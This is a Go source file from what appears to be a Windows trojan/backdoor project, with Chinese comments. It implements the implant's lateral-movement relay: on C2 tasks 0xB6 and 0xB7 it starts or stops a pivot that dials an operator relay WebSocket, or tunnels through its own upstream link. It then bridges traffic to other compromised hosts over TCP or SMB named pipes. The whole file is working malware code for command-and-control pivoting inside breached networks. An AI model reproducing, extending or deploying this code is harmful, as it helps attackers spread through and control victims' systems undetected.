package core

import (
	"errors"
	"fmt"
	"io"
	"net"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/gorilla/websocket"

	"trojan_for_windows/config"
	lat "trojan_for_windows/core/lateral"
)

// lateralMu/lateralStops 是父级进程内的横向中继表：同一 link_id 只跑一条中继。
var (
	lateralMu    sync.Mutex
	lateralStops = map[string]chan struct{}{}
)

// 0xB6 的两种中继载体形式。
const (
	// lateralRelayFormWS：连监听器中继 WebSocket 作中继通道（旧格式，带 relay_key）。
	lateralRelayFormWS = "ws"
	// lateralRelayFormStream：父级在上行链路上 OPEN(relay, link_id) 作中继通道
	// （父级自身也是内网叶子时的多级中继形式，没有中继 ws 与 relay_key）。
	lateralRelayFormStream = "stream"
)

// lateralRelayTask 是 0xB6 任务内容的解析结果。
type lateralRelayTask struct {
	// form 取 ws / stream。
	form string
	// relayURL/relayKey 只在 ws 形式有效。
	relayURL string
	relayKey string
	linkID   string
	// transport 取 smb / tcp；direction 取 bind / reverse。
	transport string
	direction string
	address   string
	timeout   int
	retry     int
}

// parseLateralRelayTask 解析 0xB6 内容，支持两种形式：
//
//	xtl1|ws|<relay_ws_url>|<relay_key>|<link_id>|<transport>|<direction>|<parent_addr>|<timeout>|<retry>
//	xtl1|stream|-|<link_id>|<transport>|<direction>|<parent_addr>|<timeout>|<retry>
//
// stream 形式的第 3 段是中继 ws 占位 "-"；同时兼容无占位段的 8 段写法
// （xtl1|stream|<link_id>|…）。
func parseLateralRelayTask(content string) (lateralRelayTask, error) {
	parts := strings.Split(content, "|")
	if len(parts) < 2 || parts[0] != "xtl1" {
		return lateralRelayTask{}, fmt.Errorf("期望 xtl1|… 前缀")
	}
	switch parts[1] {
	case lateralRelayFormWS:
		if len(parts) < 9 {
			return lateralRelayTask{}, fmt.Errorf("ws 形式段数不足：实际 %d 段", len(parts))
		}
		t := lateralRelayTask{
			form:      lateralRelayFormWS,
			relayURL:  parts[2],
			relayKey:  parts[3],
			linkID:    parts[4],
			transport: parts[5],
			direction: parts[6],
			address:   parts[7],
		}
		t.timeout = intArg(parts[8], 600)
		t.retry = 5
		if len(parts) > 9 {
			t.retry = intArg(parts[9], 5)
		}
		return t, nil
	case lateralRelayFormStream:
		base := 2
		if len(parts) >= 9 && strings.TrimSpace(parts[2]) == "-" {
			base = 3
		}
		if len(parts) < base+6 {
			return lateralRelayTask{}, fmt.Errorf("stream 形式段数不足：实际 %d 段", len(parts))
		}
		t := lateralRelayTask{
			form:      lateralRelayFormStream,
			linkID:    parts[base],
			transport: parts[base+1],
			direction: parts[base+2],
			address:   parts[base+3],
		}
		t.timeout = intArg(parts[base+4], 600)
		t.retry = 5
		if len(parts) > base+5 {
			t.retry = intArg(parts[base+5], 5)
		}
		return t, nil
	default:
		return lateralRelayTask{}, fmt.Errorf("未知中继载体形式 %q", parts[1])
	}
}

// LateralLink 处理 0xB6：建立/恢复一条横向链路中继。
//
// 父级只做字节搬运：中继通道（ws 形式的中继 WebSocket，或 stream 形式在自身
// 上行链路上 OPEN(relay, link_id) 得到的字节流）与叶子传输之间双向 copy，
// 不解析 xt-lateral/v1 帧、不做 AEAD、不持有 link_key。
func LateralLink(newkey, taskType string, taskTime int64, content string) {
	task, err := parseLateralRelayTask(content)
	if err != nil {
		TaskRetInfo(newkey, "横向链路任务参数错误："+err.Error(), taskTime)
		return
	}
	if task.transport != "smb" && task.transport != "tcp" {
		TaskRetInfo(newkey, "横向链路传输不支持："+task.transport, taskTime)
		return
	}
	if task.direction != "bind" && task.direction != "reverse" {
		TaskRetInfo(newkey, "横向链路方向不支持："+task.direction, taskTime)
		return
	}
	// stream 形式要求父级自身也是内网叶子（编译期写入了上行链路配置）。
	// 直连后门没有链路配置，按「不支持该功能」回报并继续运行（不崩）。
	if task.form == lateralRelayFormStream && config.LATERAL.LinkID == "" {
		TaskRetInfo(newkey, "不支持该功能：当前后门不是内网叶子，无法用链路中继", taskTime)
		return
	}

	lateralMu.Lock()
	if _, ok := lateralStops[task.linkID]; ok {
		lateralMu.Unlock()
		TaskRetInfo(newkey, "链路任务已在运行", taskTime)
		return
	}
	stop := make(chan struct{})
	lateralStops[task.linkID] = stop
	lateralMu.Unlock()

	go func() {
		defer func() {
			lateralMu.Lock()
			delete(lateralStops, task.linkID)
			lateralMu.Unlock()
		}()
		deadline := time.Now().Add(time.Duration(task.timeout) * time.Second)
		for {
			select {
			case <-stop:
				return
			default:
			}
			err := lateralRelayOnce(task, stop)
			if err == nil {
				return
			}
			// 链路上的永久错误（如 OPEN(relay) 被拒绝）不再重试。
			if lateralRelayPermanent(err) {
				TaskRetInfo(newkey, "横向链路中继失败："+err.Error(), taskTime)
				return
			}
			if time.Now().After(deadline) {
				TaskRetInfo(newkey, "横向链路中继失败："+err.Error(), taskTime)
				return
			}
			select {
			case <-stop:
				return
			case <-time.After(time.Duration(task.retry) * time.Second):
			}
		}
	}()
	TaskRetInfo(newkey, "横向链路中继已启动", taskTime)
}

// LateralUnlink 处理 0xB7：停止中继。
func LateralUnlink(newkey, taskType string, taskTime int64, content string) {
	linkID := strings.TrimSpace(content)
	if linkID == "" {
		TaskRetInfo(newkey, "横向链路任务参数错误", taskTime)
		return
	}
	lateralMu.Lock()
	stop, ok := lateralStops[linkID]
	if ok {
		delete(lateralStops, linkID)
	}
	lateralMu.Unlock()
	if ok {
		close(stop)
	}
	TaskRetInfo(newkey, "横向链路中继已停止", taskTime)
}

// lateralRelayPermanent 判断中继错误是否不可重试（链路关闭码不是可重试类）。
func lateralRelayPermanent(err error) bool {
	var lce *lat.LinkClosedError
	if errors.As(err, &lce) {
		return !lce.Retryable()
	}
	return false
}

// lateralRelayOnce 建立一次中继并跑到断开。
func lateralRelayOnce(task lateralRelayTask, stop <-chan struct{}) error {
	if task.form == lateralRelayFormStream {
		relay, err := openLateralRelayStream(task.linkID)
		if err != nil {
			return err
		}
		conn, err := connectLateralLeaf(task.transport, task.direction, task.address)
		if err != nil {
			_ = relay.Close()
			return err
		}
		pumpLateralStream(relay, conn, stop)
		return nil
	}
	ws, err := dialLateralRelay(task.relayURL, task.relayKey, task.linkID)
	if err != nil {
		return err
	}
	conn, err := connectLateralLeaf(task.transport, task.direction, task.address)
	if err != nil {
		_ = ws.Close()
		return err
	}
	pumpLateral(ws, conn, stop)
	return nil
}

// openLateralRelayStream 在自己的上行链路上 OPEN(relay, link_id) 打开中继通道；
// 监听器节点在该流上为子链路起链路服务端会话，父级只搬字节。
func openLateralRelayStream(linkID string) (io.ReadWriteCloser, error) {
	lk, err := ensureLateralLink()
	if err != nil {
		return nil, fmt.Errorf("横向链路不可用：%v", err)
	}
	s, err := lk.OpenStream(lat.PurposeRelay, linkID)
	if err != nil {
		return nil, fmt.Errorf("链路中继流打开失败：%v", err)
	}
	return s, nil
}

func dialLateralRelay(url, relayKey, linkID string) (*websocket.Conn, error) {
	d := websocket.Dialer{HandshakeTimeout: 10 * time.Second}
	h := make(map[string][]string)
	h["X-XT-Relay-Key"] = []string{relayKey}
	h["X-XT-Edge-Id"] = []string{CurrentBeaconID()}
	ws, _, err := d.Dial(url, h)
	if err != nil {
		return nil, err
	}
	_ = ws.SetReadDeadline(time.Now().Add(10 * time.Second))
	if err := ws.WriteMessage(websocket.TextMessage, []byte("hello|xtlateral-relay/v1|"+linkID+"|"+CurrentBeaconID())); err != nil {
		_ = ws.Close()
		return nil, err
	}
	mt, msg, err := ws.ReadMessage()
	if err != nil || mt != websocket.TextMessage || string(msg) != "ready|"+linkID {
		_ = ws.Close()
		if err == nil {
			err = fmt.Errorf("中继握手应答不符")
		}
		return nil, err
	}
	_ = ws.SetReadDeadline(time.Time{})
	return ws, nil
}

func connectLateralLeaf(transport, direction, addr string) (io.ReadWriteCloser, error) {
	switch transport + "/" + direction {
	case "tcp/bind":
		return net.DialTimeout("tcp", addr, 10*time.Second)
	case "smb/bind":
		// Windows 命名管道客户端：必须用 overlapped 句柄，否则 link 握手后
		// 客户端 WriteFile 会与服务端 ReadFile 互相阻塞。读写由
		// overlappedPipeConn 自己驱动（不交给 os.File/IOCP）。
		return openPipeClient(addr)
	case "tcp/reverse":
		ln, err := net.Listen("tcp", addr)
		if err != nil {
			return nil, err
		}
		defer ln.Close()
		if tl, ok := ln.(*net.TCPListener); ok {
			_ = tl.SetDeadline(time.Now().Add(30 * time.Second))
		}
		c, err := ln.Accept()
		if err != nil {
			return nil, err
		}
		return c, nil
	default:
		return nil, fmt.Errorf("不支持的传输/方向：%s/%s", transport, direction)
	}
}

func pumpLateral(ws *websocket.Conn, conn io.ReadWriteCloser, stop <-chan struct{}) {
	done := make(chan struct{}, 2)
	go func() {
		defer func() { done <- struct{}{} }()
		for {
			mt, r, err := ws.NextReader()
			if err != nil {
				return
			}
			if mt != websocket.BinaryMessage {
				continue
			}
			if _, err := io.Copy(conn, r); err != nil {
				return
			}
		}
	}()
	go func() {
		defer func() { done <- struct{}{} }()
		buf := make([]byte, 32<<10)
		for {
			n, err := conn.Read(buf)
			if n > 0 {
				if werr := ws.WriteMessage(websocket.BinaryMessage, buf[:n]); werr != nil {
					return
				}
			}
			if err != nil {
				return
			}
		}
	}()
	select {
	case <-stop:
	case <-done:
	}
	_ = ws.Close()
	_ = conn.Close()
}

// pumpLateralStream 在中继字节流与叶子传输之间双向 copy（stream 形式）。
// 中继通道本身就是字节流，不需要拆装 WebSocket 帧。
func pumpLateralStream(relay, conn io.ReadWriteCloser, stop <-chan struct{}) {
	done := make(chan struct{}, 2)
	go func() {
		defer func() { done <- struct{}{} }()
		_, _ = io.Copy(conn, relay)
	}()
	go func() {
		defer func() { done <- struct{}{} }()
		_, _ = io.Copy(relay, conn)
	}()
	select {
	case <-stop:
	case <-done:
	}
	_ = relay.Close()
	_ = conn.Close()
}

func intArg(s string, fallback int) int {
	n, err := strconv.Atoi(strings.TrimSpace(s))
	if err != nil || n <= 0 {
		return fallback
	}
	return n
}
